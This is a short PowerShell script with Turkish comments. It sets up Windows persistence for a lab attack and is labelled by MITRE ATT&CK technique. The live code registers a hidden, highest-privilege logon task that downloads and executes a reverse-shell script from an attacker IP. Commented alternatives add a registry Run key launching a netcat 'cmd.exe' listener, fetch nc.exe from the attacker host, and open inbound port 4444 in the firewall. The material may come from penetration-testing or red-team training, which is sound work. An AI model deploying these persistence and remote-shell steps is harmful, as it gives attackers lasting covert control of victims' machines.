# =====================================================================
#  Persistence — Scheduled Task (T1053.005) + alternatifler
#  SADECE izole lab kurban VM'inde. Yönetici PowerShell.
#  abc.ps1 = reverse shell fonksiyonu; saldırgan HTTP'sinden çekilir.
# =====================================================================
$Attacker = "192.168.4.155"

# --- Yol 1: Scheduled Task (her oturum açılışında) ---
$Action  = New-ScheduledTaskAction -Execute "powershell.exe" `
    -Argument "-ExecutionPolicy Bypass -WindowStyle Hidden -Command IEX(New-Object Net.WebClient).DownloadString('http://$Attacker/abc.ps1')"
$Trigger = New-ScheduledTaskTrigger -AtLogOn
Register-ScheduledTask -TaskName "MyLoginTask" -Action $Action -Trigger $Trigger `
    -User "$env:UserName" -RunLevel Highest

# --- Yol 2: Registry Run key (T1547.001) ---
# reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v nc /t REG_SZ /d "c:\windows\nc.exe -Ldp 4444 -e cmd.exe" /f

# --- Yol 3: Netcat bind shell + firewall kuralı ---
# Invoke-WebRequest -Uri "http://$Attacker/nc.exe" -OutFile nc.exe
# New-NetFirewallRule -DisplayName "Allow nc" -Direction Inbound -Action Allow -Protocol TCP -LocalPort 4444 -Profile Any
